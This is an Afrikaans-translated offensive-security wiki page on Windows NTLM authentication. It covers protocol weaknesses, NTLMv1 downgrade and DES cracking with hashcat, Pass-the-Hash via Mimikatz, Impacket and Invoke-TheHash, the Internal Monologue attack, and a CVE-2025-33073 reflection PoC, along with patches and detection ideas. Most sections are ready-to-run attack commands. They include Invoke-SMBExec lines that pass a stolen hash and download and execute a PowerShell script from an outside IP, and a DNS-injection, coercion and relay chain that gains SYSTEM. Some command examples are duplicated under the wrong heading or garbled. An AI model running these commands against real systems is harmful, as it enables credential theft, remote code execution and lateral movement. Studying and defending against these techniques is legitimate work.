# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

In omgewings waar **Windows XP en Server 2003** gebruik word, word LM (Lan Manager)-hashes gebruik, hoewel dit algemeen bekend is dat hulle maklik gekompromitteer kan word. ’n Spesifieke LM-hash, `AAD3B435B51404EEAAD3B435B51404EE`, dui op ’n situasie waar LM nie gebruik word nie: dit is die hash vir ’n leë string.

Die **Kerberos**-stawingsprotokol is by verstek die primêre metode wat gebruik word. NTLM (NT LAN Manager) word onder spesifieke omstandighede gebruik: wanneer Active Directory ontbreek, die domein nie bestaan nie, Kerberos weens verkeerde konfigurasie nie werk nie, of ’n verbinding met ’n IP-adres eerder as ’n geldige gasheernaam probeer word.

Die teenwoordigheid van die **"NTLMSSP"**-kopteks in netwerkpakkies dui op ’n NTLM-stawingsproses.

Ondersteuning vir die stawingsprotokolle LM, NTLMv1 en NTLMv2 word verskaf deur ’n spesifieke DLL by `%windir%\Windows\System32\msv1\_0.dll`.

**Kernpunte**:

- LM-hashes is kwesbaar, en ’n leë LM-hash (`AAD3B435B51404EEAAD3B435B51404EE`) dui aan dat LM nie gebruik word nie.
- Kerberos is die verstekstawingsmetode; NTLM word slegs onder sekere omstandighede gebruik.
- NTLM-stawingspakkies kan aan die "NTLMSSP"-kopteks uitgeken word.
- Die protokolle LM, NTLMv1 en NTLMv2 word deur die stelsellêer `msv1\_0.dll` ondersteun.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 en NTLMv2

Jy kan nagaan en instel watter protokol gebruik sal word:

### <span class="translation-source-anchor" id="gui"></span>Grafiese gebruikerskoppelvlak

Voer _secpol.msc_ uit -> Plaaslike beleide -> Sekuriteitsopsies -> Netwerksekuriteit: LAN Manager-stawingsvlak. Daar is 6 vlakke (van 0 tot 5).

![LM, NTLMv1 en NTLMv2 - Grafiese gebruikerskoppelvlak: Voer secpol.msc uit - Plaaslike beleide - Sekuriteitsopsies - Netwerksekuriteit: LAN Manager-stawingsvlak. Daar is 6 vlakke (van 0 tot 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Register

Dit stel die vlak op 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Moontlike waardes:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Basiese NTLM-domeinverifikasieskema

1. Die **gebruiker** voer sy **aanmeldbesonderhede** in
2. Die kliëntrekenaar **stuur ’n verifikasieversoek** en stuur die **domeinnaam** en die **gebruikersnaam**
3. Die **bediener** stuur die **uitdaging**
4. Die **kliënt enkripteer** die **uitdaging** met die wagwoord se hash as sleutel en stuur dit as antwoord
5. Die **bediener stuur** die **domeinnaam, die gebruikersnaam, die uitdaging en die antwoord** aan die **domeinbeheerder**. As daar **nie** ’n Active Directory opgestel is nie, of die domeinnaam dieselfde as die bediener se naam is, word die aanmeldbewyse **plaaslik nagegaan**.
6. Die **domeinbeheerder gaan na of alles korrek is** en stuur die inligting na die bediener

Die **bediener** en die **domeinbeheerder** kan ’n **veilige kanaal** via die **Netlogon**-diens skep, aangesien die domeinbeheerder die bediener se wagwoord ken (dit is in die **NTDS.DIT**-databasis).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Plaaslike NTLM-verifikasieskema

Die verifikasie verloop soos **voorheen, maar** die **bediener** ken die **gebruiker se hash**, wat in die **SAM**-lêer is. In plaas daarvan om die domeinbeheerder te vra, sal die **bediener self nagaan** of die gebruiker kan aanmeld.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>NTLMv1-uitdaging

Die **uitdaging is 8 grepe lank** en die **antwoord is 24 grepe** lank.

Die **NT-hash (16 grepe)** word in **3 dele van 7 grepe elk** verdeel (7B + 7B + (2B+0x00\*5)): die **laaste deel word met nulle gevul**. Daarna word die **uitdaging** afsonderlik met elke deel **geënkripteer** en die **resulterende** geënkripteerde grepe word **saamgevoeg**. Totaal: 8B + 8B + 8B = 24 grepe.

**Probleme**:

- Gebrek aan **ewekansigheid**
- Die 3 dele kan **afsonderlik aangeval word** om die NT-hash te vind
- **DES kan gekraak word**
- Die 3de sleutel bestaan altyd uit **5 nulle**.
- Met **dieselfde uitdaging** sal die **antwoord** **dieselfde** wees. Jy kan dus die string "**1122334455667788**" as ’n **uitdaging** aan die slagoffer gee en die antwoord aanval met **voorafberekende reënboogtabelle**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>NTLMv1-aanval

Onbeperkte delegering is minder algemeen in moderne omgewings, maar ’n bereikbare **Print Spooler-diens** kan steeds misbruik word om verifikasie na so ’n gasheer af te dwing.

Jy kan aanmeldbesonderhede/sessies wat jy reeds in die AD het, misbruik om **die drukker te vra om te verifieer** teen ’n **gasheer onder jou beheer**. Dan kan jy met `metasploit auxiliary/server/capture/smb` of `responder` **die verifikasie-uitdaging op 1122334455667788 stel**, die verifikasiepoging vasvang en, as dit **NTLMv1** gebruik het, dit **kraak**.\
As jy `responder` gebruik, kan jy probeer om **die vlag `--lm` te gebruik** om die **verifikasie** te probeer **afgradeer**.\
_Let daarop dat die verifikasie vir hierdie tegniek NTLMv1 moet gebruik (NTLMv2 is nie geskik nie)._

Onthou dat die drukker die rekenaarrekening tydens verifikasie sal gebruik, en rekenaarrekeninge gebruik **lang en ewekansige wagwoorde** wat jy **waarskynlik nie sal kan kraak nie** met gewone **woordelyste**. Maar **NTLMv1**-verifikasie **gebruik DES** ([meer inligting hier](#ntlmv1-challenge)), dus sal jy dit kan kraak deur dienste te gebruik wat spesifiek vir die kraak van DES bedoel is (jy kan byvoorbeeld [https://crack.sh/](https://crack.sh) of [https://ntlmv1.com/](https://ntlmv1.com) gebruik).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>NTLMv1-aanval met hashcat

NTLMv1 kan ook met [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi) aangeval word, wat vasgevangde NTLMv1-boodskappe omskakel na formate wat vir Hashcat geskik is.<sup>[[1]](#references)</sup>

Die opdrag

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

sal die volgende uitvoer:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Skep 'n lêer met die volgende inhoud:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Voer hashcat uit (verspreide verwerking is die beste, met ’n hulpmiddel soos hashtopolis), want anders sal dit etlike dae duur.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

In hierdie geval weet ons dat die wagwoord hiervoor password is, so ons gaan ter wille van die demonstrasie kul:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Ons moet nou die hashcat-utilities gebruik om die gekraakte des-sleutels in dele van die NTLM-hash om te skakel:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Laastens, die laaste deel:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Kombineer hulle saam:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### NTLMv2-challenge

Die **challenge-lengte is 8 grepe** en **2 reaksies word gestuur**: Een is **24 grepe** lank en die lengte van die **ander** is **veranderlik**.

**Die eerste reaksie** word geskep deur die **string** wat uit die **kliënt en die domein** saamgestel is, met **HMAC_MD5** te versleutel en die **MD4-hash** van die **NT-hash** as **sleutel** te gebruik. Daarna word die **resultaat** as **sleutel** gebruik om die **challenge** met **HMAC_MD5** te versleutel. Hierby word **’n kliënt-challenge van 8 grepe gevoeg**. Totaal: 24 grepe.

Die **tweede reaksie** word geskep met **verskeie waardes** (’n nuwe kliënt-challenge, ’n **tydstempel** om **herhalingsaanvalle** te voorkom ...)

As jy ’n **PCAP met ’n suksesvolle stawingsuitruiling** het, onttrek die domein, gebruikersnaam, bediener-challenge en NTLMv2-reaksie, formateer die opname vir Hashcat en gebruik modus `5600` om die wagwoord te probeer herwin. Die geargiveerde praktiese deurloop bevat die prosedure om die pakkievelde te onttrek, terwyl Hashcat se voorbeelde die huidige aanvaarde formaat definieer.<sup>[[2]](#references)[[7]](#references)</sup>

## Pass-the-Hash

**Sodra jy die slagoffer se hash het**, kan jy dit gebruik om **die slagoffer na te doen**.\
Jy moet ’n **hulpmiddel** gebruik wat die **NTLM-stawing met** daardie **hash** sal **uitvoer**, **of** jy kan ’n nuwe **sessionlogon** skep en daardie **hash** in **LSASS** **inspuit**, sodat daardie **hash gebruik sal word** wanneer enige **NTLM-stawing uitgevoer word**. Die laaste opsie is wat mimikatz doen.

**Onthou asseblief dat jy ook Pass-the-Hash-aanvalle met rekenaarrekeninge kan uitvoer.**

### **Mimikatz**

**Moet as administrateur uitgevoer word**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Dit begin ’n proses onder die huidige plaaslike gebruiker, terwyl LSASS die verskafde aanmeldbesonderhede met die uitgaande netwerkaanmelding daarvan assosieer. Jy kan dan toegang tot netwerkhulpbronne kry as die verskafde gebruiker, soortgelyk aan `runas /netonly`, sonder om die wagwoord in gewone teks te ken.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash vanaf Linux

Jy kan kode op Windows-masjiene uitvoer deur Pass-the-Hash vanaf Linux te gebruik.\
[**Sien praktiese voorbeelde van Pass-the-Hash-uitvoering met Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-saamgestelde-nutsmiddels"></span><span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Saamgestelde Impacket-nutsprogramme vir Windows

Jy kan[ Impacket-binêre lêers vir Windows hier aflaai](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (In hierdie geval moet jy ’n opdrag spesifiseer; cmd.exe en powershell.exe is nie geskik om ’n interaktiewe shell te verkry nie)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Daar is nog verskeie ander Impacket-binêre lêers...

### Invoke-TheHash

Jy kan die PowerShell-skripte hier kry: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Hierdie funksie kombineer die voorafgaande modusse. Jy kan **verskeie gashere** opgee, geselekteerde teikens uitsluit en _SMBExec, WMIExec, SMBClient,_ of _SMBEnum_ kies. As jy **SMBExec** of **WMIExec** sonder ’n _**Command**_-parameter kies, kontroleer dit slegs of jy oor voldoende toestemmings beskik.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### [Evil-WinRM Pass the Hash](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### Windows Credentials Editor (WCE)

**Moet as administrateur uitgevoer word**

Hierdie hulpmiddel doen dieselfde as mimikatz (wysig LSASS-geheue).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="handmatige-windows-afstanduitvoering-met-gebruikersnaam-en-wagwoord"></span><span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Handmatige afstandsuitvoering op Windows met ’n gebruikersnaam en wagwoord


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="onttrekking-van-aanmeldbewyse-vanaf-n-windows-gasheer"></span><span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Onttrekking van aanmeldbesonderhede vanaf ’n Windows-gasheer

Vir meer inligting, sien [**Steel van Windows-aanmeldbesonderhede**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Internal Monologue-aanval

Die Internal Monologue-aanval is ’n onopvallende tegniek om aanmeldbesonderhede te onttrek waarmee ’n aanvaller NTLM-hashes van ’n slagoffer se masjien kan verkry **sonder om direk met die LSASS-proses te kommunikeer**. Anders as Mimikatz, wat hashes direk uit die geheue lees en dikwels deur eindpuntsekuriteitsoplossings of Credential Guard geblokkeer word, gebruik hierdie aanval **plaaslike oproepe na die NTLM-stawingspakket (MSV1_0) via die Security Support Provider Interface (SSPI)**. Die aanvaller **verlaag eers die sekuriteitsvlak van NTLM-instellings** (bv. LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic) om te verseker dat NetNTLMv1 toegelaat word. Daarna neem hulle bestaande gebruikertokens oor wat uit lopende prosesse verkry is en aktiveer NTLM-stawing plaaslik om NetNTLMv1-antwoorde met ’n bekende uitdaging te genereer.<sup>[[4]](#references)</sup>

Nadat hierdie NetNTLMv1-antwoorde vasgelê is, kan die aanvaller die oorspronklike NTLM-hashes vinnig met **voorafberekende reënboogtabelle** herwin, wat verdere Pass-the-Hash-aanvalle vir laterale beweging moontlik maak. Van deurslaggewende belang is dat die Internal Monologue-aanval onopvallend bly omdat dit nie netwerkverkeer genereer, kode inspuit of direkte geheuestortings veroorsaak nie. Dit maak dit moeiliker vir verdedigers om op te spoor as tradisionele metodes soos Mimikatz.

As NetNTLMv1 weens afgedwonge sekuriteitsbeleide nie aanvaar word nie, kan die aanvaller dalk nie ’n NetNTLMv1-antwoord verkry nie.

Om hierdie geval te hanteer, is die Internal Monologue-nutsmiddel opgedateer: Dit verkry dinamies ’n bedienertoken met `AcceptSecurityContext()` om steeds **NetNTLMv2-antwoorde vas te lê** as NetNTLMv1 misluk. Hoewel NetNTLMv2 baie moeiliker is om te kraak, bied dit in beperkte gevalle steeds ’n moontlikheid vir relay-aanvalle of vanlyn brute-force-aanvalle.

Die PoC is beskikbaar by **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>NTLM Relay en Responder

**Lees hier ’n meer gedetailleerde gids oor hoe om hierdie aanvalle uit te voer:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Ontleed NTLM-uitdagings uit ’n netwerkopname

**Jy kan gebruik maak van** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>NTLM- en Kerberos-*weerkaatsing* via geserialiseerde SPN’s (CVE-2025-33073)

Windows bevat verskeie versagtingsmaatreëls wat *weerkaatsingsaanvalle* probeer voorkom waarin NTLM- of Kerberos-stawing wat van ’n gasheer afkomstig is, na **dieselfde** gasheer teruggestuur word om SYSTEM-regte te verkry.  

Microsoft het die meeste openbare aanvalskettings met MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) en latere regstellings verbreek. **CVE-2025-33073** toon egter dat die beskerming steeds omseil kan word deur uit te buit hoe die **SMB-kliënt Service Principal Names (SPN’s) afkap** wanneer dit *gemarshalleerde* (geserialiseerde) teikeninligting bevat.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-van-die-fout"></span><span class="translation-source-anchor" id="tldr-of-the-bug"></span>Kortliks: die fout
1. ’n Aanvaller registreer ’n **DNS A-rekord** waarvan die etiket ’n gemarshalleerde SPN enkodeer – bv.
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Die slagoffer word gedwing om teen daardie gasheernaam te staaf (PetitPotam, DFSCoerce, ens.).
3. Wanneer die SMB-kliënt die teikenstring `cifs/srv11UWhRCAAAAA…` aan `lsasrv!LsapCheckMarshalledTargetInfo` deurgee, **stroop** die oproep na `CredUnmarshalTargetInfo` die geserialiseerde datablok weg, sodat **`cifs/srv1`** oorbly.
4. `msv1_0!SspIsTargetLocalhost` (of die Kerberos-ekwivalent) beskou die teiken nou as *localhost* omdat die kort gasheerdeel met die rekenaarnaam (`SRV1`) ooreenstem.
5. Gevolglik stel die bediener `NTLMSSP_NEGOTIATE_LOCAL_CALL` en voeg **LSASS se SYSTEM-toegangstoken** by die konteks in (vir Kerberos word ’n subsessiesleutel geskep wat as SYSTEM gemerk is).
6. Deur daardie stawing met `ntlmrelayx.py` **of** `krbrelayx.py` aan te stuur, verkry die aanvaller volle SYSTEM-regte op dieselfde gasheer.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>Vinnige PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patches-en-versagtings"></span><span class="translation-source-anchor" id="patch--mitigations"></span>Regstellings en versagtings
* Die KB-regstelling vir **CVE-2025-33073** voeg ’n kontrole in `mrxsmb.sys::SmbCeCreateSrvCall` by wat enige SMB-verbinding blokkeer waarvan die teiken gemarshaleerde inligting bevat (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Dwing **SMB-ondertekening** af op SMB-aflosbestemmings. Evalueer vir ander bestemmings daardie protokol se eie ondertekenings- of Extended Protection-vereistes en regstellingsvlak; SMB-ondertekening alleen bepaal nie of ’n HTTPS WinRM-aflos moontlik is nie.
* Monitor DNS-rekords wat soos `*<base64>...*` lyk en blokkeer vektore wat verifikasie afdwing (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Opsporingsidees
* Netwerkvasleggings met `NTLMSSP_NEGOTIATE_LOCAL_CALL` waar die kliënt se IP-adres ≠ die bediener se IP-adres.
* Kerberos AP-REQ wat ’n subsessiesleutel en ’n kliëntprinsipaal gelyk aan die gasheernaam bevat.
* Windows-gebeurtenisse 4624/4648 waarin SYSTEM-aanmeldings onmiddellik gevolg word deur afgeleë SMB-skryfbewerkings vanaf dieselfde gasheer.<sup>[[5]](#references)</sup>

’n DNS-naam met geserialiseerde teikeninligting kan ook afgedwonge verifikasie na ’n aanvaller stuur vir ’n **kruisprotokol-aflos** na ’n AD CS-webinskrywingsendpunt. Dit is ’n afsonderlike uitkoms van weerkaatsing op dieselfde gasheer: die [ESC8-inskrywingsvoorwaardes](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), DNS-skryfregte, ’n roete om verifikasie af te dwing, en die teiken se regstellingsvlak moet onafhanklik geëvalueer word.

Vir die plaaslike weerkaatsingsvariant van **Maart 2026** wat **SMB se arbitrêre poorte** en **TCP-verbindingshergebruik** misbruik om `NT AUTHORITY\SYSTEM` te bereik, sien:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings
- [1] [evilmog/ntlmv1-multi – NTLMv1-multifunksiehulpmiddel](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashcat-voorbeeldhashes – NetNTLMv2 (modus 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – PowerShell Pass The Hash-hulpmiddels](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Internal Monologue-aanval: Verkryging van NTLM-hashes sonder om aan LSASS te raak](https://github.com/eladshamir/Internal-Monologue)
- [5] [NTLM-weerkaatsing is dood, lank lewe NTLM-weerkaatsing!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Kraak van ’n NTLMv2-hash – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
